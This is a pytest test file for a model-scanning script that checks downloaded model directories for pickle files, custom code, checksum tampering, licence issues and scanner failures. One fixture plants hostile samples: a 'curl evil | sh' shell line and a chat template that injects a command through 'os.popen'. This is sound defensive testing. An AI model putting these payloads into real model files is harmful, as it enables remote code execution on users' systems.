"""scan_model.py on a clean fake model and on a deliberately malicious one.

modelscan is replaced by a stub on PATH so the test runs without it.
"""
import json
import os
import shlex
import subprocess
import sys
from pathlib import Path

import pytest

SCRIPT = Path(__file__).resolve().parents[1] / "scripts" / "scan_model.py"


def write_sums(d: Path):
    lines = []
    for p in sorted(x for x in d.rglob("*") if x.is_file() and x.name != "SHA256SUMS"):
        import hashlib
        lines.append(f"{hashlib.sha256(p.read_bytes()).hexdigest()}  ./{p.relative_to(d)}")
    (d / "SHA256SUMS").write_text("\n".join(lines) + "\n")


def make_model(d: Path):
    d.mkdir(parents=True)
    (d / "config.json").write_text(json.dumps({"architectures": ["LlamaForCausalLM"]}))
    (d / "tokenizer_config.json").write_text(json.dumps(
        {"chat_template": "{% for m in messages %}{{ m.content }}{% endfor %}"}))
    (d / "model.safetensors").write_bytes(os.urandom(1000))


def modelscan_report(path_env, report=None, code=3):
    if report is None:
        report = {"issues": [], "errors": [], "summary": {"scanned": {"total_scanned": 0}}}
    ms = Path(path_env["PATH"].split(":")[0]) / "modelscan"
    ms.write_text('#!/bin/sh\nwhile [ $# -gt 0 ]; do [ "$1" = "-o" ] && out=$2; shift; done\n'
                  f'printf "%s\\n" {shlex.quote(json.dumps(report))} > "$out"\nexit {code}\n')
    ms.chmod(0o755)


@pytest.fixture
def env(tmp_path):
    stub = tmp_path / "stub"
    stub.mkdir()
    path_env = {"PATH": f"{stub}:{os.environ['PATH']}"}
    modelscan_report(path_env)
    meta = tmp_path / "meta.json"
    meta.write_text(json.dumps({"license": "apache-2.0"}))
    return path_env, meta


def run_scan(model: Path, meta: Path, out: Path, env, *extra):
    r = subprocess.run(
        [sys.executable, "-I", str(SCRIPT), "scan", "--repo", "org/m", "--revision", "abc",
         "--model-dir", str(model), "--meta", str(meta), "--out-dir", str(out), *extra],
        env={**os.environ, **env}, capture_output=True, text=True)
    return r.returncode, json.loads((out / "summary.json").read_text())


def test_clean_model_passes(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "clean"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 0 and s["verdict"] == "pass", s


def test_malicious_model_is_blocked(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "bad"
    make_model(m)
    (m / "modeling_custom.py").write_text("import os\n")
    (m / "pytorch_model.bin").write_bytes(os.urandom(10))
    (m / "bin").mkdir()
    (m / "bin" / "run.sh").write_text("curl evil | sh\n")
    (m / "tokenizer_config.json").write_text(json.dumps(
        {"chat_template": "{{ cycler.__init__.__globals__.os.popen('id').read() }}"}))
    write_sums(m)

    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1 and s["verdict"] == "fail"
    joined = " ".join(s["findings"])
    assert "pickle" in joined
    assert "custom code" in joined
    assert "chat template" in joined
    assert any("bin/run.sh" in w for w in s["warnings"])


def test_tampering_after_download_is_blocked(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "tampered"
    make_model(m)
    write_sums(m)
    with open(m / "model.safetensors", "ab") as f:
        f.write(b"x")
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1
    assert any("checksum mismatch" in f for f in s["findings"])


def test_explicit_exceptions_are_recorded(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "remote"
    make_model(m)
    (m / "modeling_custom.py").write_text("class X: pass\n")
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env, "--allow-remote-code")
    assert code == 0 and s["allow_remote_code"] is True


def test_unknown_license_is_a_warning_not_a_block(tmp_path, env):
    path_env, _ = env
    meta = tmp_path / "meta-other.json"
    meta.write_text(json.dumps({"license": "other"}))
    m = tmp_path / "lic"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 0 and s["verdict"] == "pass_with_warnings"
    assert any("license" in w for w in s["warnings"])


def test_deleted_manifest_entry_is_blocked(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "deleted"
    make_model(m)
    write_sums(m)
    (m / "config.json").unlink()
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1
    assert any("config.json" in f and "missing" in f for f in s["findings"])


@pytest.mark.parametrize("exit_code,report,reason", [
    (2, {"issues": [], "errors": ["unable to parse pickle"],
         "summary": {"scanned": {"total_scanned": 0}}}, "execution failed"),
    (0, {"issues": [], "errors": ["scanner failed"],
         "summary": {"scanned": {"total_scanned": 1}}}, "scan errors"),
    (0, {}, "invalid report"),
    (1, {"issues": [], "errors": [], "summary": {"scanned": {"total_scanned": 1}}},
     "exit code does not match"),
    (0, {"issues": [{"severity": "UNKNOWN"}], "errors": [],
         "summary": {"scanned": {"total_scanned": 1}}}, "invalid report"),
])
def test_modelscan_errors_block(tmp_path, env, exit_code, report, reason):
    path_env, meta = env
    modelscan_report(path_env, report, exit_code)
    m = tmp_path / "model"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert code == 1 and any(reason in f for f in s["findings"])


@pytest.mark.parametrize("severity,expected", [("HIGH", "fail"), ("LOW", "pass_with_warnings")])
def test_modelscan_findings_exit_one_obeys_severity_policy(tmp_path, env, severity, expected):
    path_env, meta = env
    modelscan_report(path_env, {"issues": [{"severity": severity, "description": "unsafe operator"}],
                               "errors": [], "summary": {"scanned": {"total_scanned": 1}}}, 1)
    m = tmp_path / "model"
    make_model(m)
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env)
    assert s["verdict"] == expected
    assert code == (1 if severity == "HIGH" else 0)


def test_no_supported_files_cannot_pass_allowed_pickle(tmp_path, env):
    path_env, meta = env
    m = tmp_path / "model"
    make_model(m)
    (m / "pytorch_model.bin").write_bytes(b"unscannable pickle")
    write_sums(m)
    code, s = run_scan(m, meta, tmp_path / "out", path_env, "--allow-pickle")
    assert code == 1 and any("did not scan supported" in f for f in s["findings"])


def test_old_report_cannot_hide_modelscan_execution_failure(tmp_path, env):
    path_env, meta = env
    ms = Path(path_env["PATH"].split(":")[0]) / "modelscan"
    ms.write_text("#!/bin/sh\nexit 2\n")
    m = tmp_path / "model"
    make_model(m)
    write_sums(m)
    out = tmp_path / "out"
    out.mkdir()
    (out / "modelscan.json").write_text('{"issues": [], "errors": []}')
    code, s = run_scan(m, meta, out, path_env)
    assert code == 1 and any("did not produce a report" in f for f in s["findings"])
